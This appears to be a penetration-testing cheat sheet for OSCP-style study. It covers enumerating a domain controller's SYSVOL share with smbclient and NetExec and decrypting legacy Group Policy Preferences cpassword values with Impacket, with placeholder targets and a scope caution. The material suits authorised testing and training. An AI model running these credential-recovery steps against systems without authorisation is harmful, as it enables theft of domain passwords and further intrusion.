# Group Policy Preferences (GPP) Password Extraction

## Objective
Find legacy Group Policy Preferences files that may contain an encrypted `cpassword` value and recover the password where the known published key makes this possible.

## Minimal theory
Older GPP deployments sometimes stored passwords in XML policy files as `cpassword`. Microsoft published the AES key used by this legacy feature, so these values are recoverable. Current patched environments should not create new GPP passwords this way.

## Prerequisites
- Read access to SYSVOL, normally available to authenticated domain users and sometimes anonymous users.
- Domain and DC details.

## Enumeration

**Kali / Linux**
```bash
# List SYSVOL shares and check access.
smbclient -L //__DC_IP__/ -N
# Connect to SYSVOL using known domain credentials.
smbclient //__DC_IP__/SYSVOL -U '__DOMAIN_FQDN__/__USERNAME__'
```

Inside smbclient:
```text
ls
recurse ON
ls
```

**Alternative: NetExec**
```bash
# Enumerate readable SMB shares.
nxc smb __DC_IP__ -d '__DOMAIN_FQDN__' -u '__USERNAME__' -p '__PASSWORD__' --shares
```

## Search and decrypt

After downloading policy XML files from SYSVOL:
```bash
# Search downloaded policy files for cpassword attributes.
grep -Rni 'cpassword' __LOCAL_POLICY_DIRECTORY__
# Decrypt a discovered cpassword value using the Impacket helper.
impacket-gpp-decrypt '__CPASSWORD_VALUE__'
```

## Command breakdown
- `smbclient -L`: list SMB shares.
- `-N`: attempt a null/anonymous session without prompting for a password.
- `//__DC_IP__/SYSVOL`: SYSVOL share on the DC.
- `-U`: username for SMB authentication.
- `recurse ON`: enables recursive listing in smbclient.
- `nxc smb --shares`: lists shares and access information.
- `grep -Rni`: recursively searches, ignores case and prints line numbers.
- `impacket-gpp-decrypt`: decrypts a legacy GPP cpassword value.

## Verification
A decrypted value is only a recovered secret. Determine which account or configuration it belongs to, then validate it against an in-scope service without spraying it broadly.

## Troubleshooting
- **Access denied to SYSVOL**: verify credentials and share permissions.
- **No cpassword found**: this legacy storage may not exist.
- **Decrypt helper missing**: install/use the Impacket scripts package appropriate to the Kali environment.
- **Recovered password fails**: it may be stale or associated with a local account, not the domain account.

## OSCP notes
SYSVOL enumeration is a standard credential-hunting check. Search scripts, XML and policy files for credentials, not only `cpassword`.

## References
- https://github.com/fortra/impacket
- https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gppref/
